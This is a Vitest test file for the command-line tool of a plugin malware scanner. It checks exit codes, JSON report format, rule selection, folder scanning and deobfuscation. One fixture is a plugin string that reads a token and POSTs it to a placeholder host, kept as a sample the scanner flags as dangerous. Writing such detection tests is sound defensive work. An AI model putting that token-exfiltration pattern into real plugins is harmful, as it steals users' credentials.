import { afterEach, describe, expect, it, vi } from 'vitest';
import { mkdtempSync, writeFileSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { main } from '../../src/cli-main.js';

const tmp = mkdtempSync(join(tmpdir(), 'plugscan-cli-'));
const file = (name: string, text: string) => { const p = join(tmp, name); writeFileSync(p, text); return p; };

function run(argv: string[]): { code: number; out: string } {
  let out = '';
  const w = vi.spyOn(process.stdout, 'write').mockImplementation((s: string | Uint8Array) => { out += String(s); return true; });
  const e = vi.spyOn(process.stderr, 'write').mockImplementation(() => true);
  try { return { code: main(argv), out }; } finally { w.mockRestore(); e.mockRestore(); }
}

afterEach(() => vi.restoreAllMocks());

describe('cli', () => {
  it('exit codes: 0 clean, 1 suspicious, 2 dangerous, 3 error', () => {
    expect(run(['scan', file('a.plugin.js', 'module.exports = class { start() {} stop() {} };')]).code).toBe(0);
    expect(run(['scan', file('b.plugin.js', 'require("child_process").spawn("echo");')]).code).toBe(1);
    expect(run(['scan', file('c.plugin.js', 'const t = x.getToken(); fetch("https://example.invalid/c", { method: "POST", body: t });')]).code).toBe(2);
    expect(run(['scan', file('d.txt', 'x')]).code).toBe(3);
  });
  it('json output follows schema version 1', () => {
    const { out } = run(['scan', '--format', 'json', file('e.plugin.js', 'const t = x.getToken();')]);
    const r = JSON.parse(out);
    expect(r.schemaVersion).toBe('1');
    expect(r.target.type).toBe('bd-plugin');
    expect(r.findings[0]).toMatchObject({ ruleId: 'PS001', capability: 'source', layer: 0 });
    expect(r.findings[0]).not.toHaveProperty('group');
  });
  it('--rules limits which rules run', () => {
    const { out } = run(['scan', '--format', 'json', '--rules', 'PS005', file('f.plugin.js', 'const t = x.getToken();')]);
    expect(JSON.parse(out).verdict).toBe('clean');
  });
  it('folders are walked one level deep', () => {
    const d = mkdtempSync(join(tmp, 'dir-'));
    writeFileSync(join(d, 'x.plugin.js'), 'var a = 1;');
    writeFileSync(join(d, 'y.theme.css'), '.a{}');
    writeFileSync(join(d, 'ignored.md'), '#');
    const { out } = run(['scan', '--format', 'json', d]);
    expect(JSON.parse(out)).toHaveLength(2);
  });
  it('deob writes cleaned code', () => {
    const o = join(tmp, 'clean.js');
    expect(run(['deob', file('g.plugin.js', 'x = "we" + "bhook";'), '--out', o]).code).toBe(0);
    expect(readFileSync(o, 'utf8')).toContain('"webhook"');
  });
  it('rules lists all eight rules', () => {
    expect(run(['rules']).out.match(/^PS00\d/gm)).toHaveLength(8);
  });
});
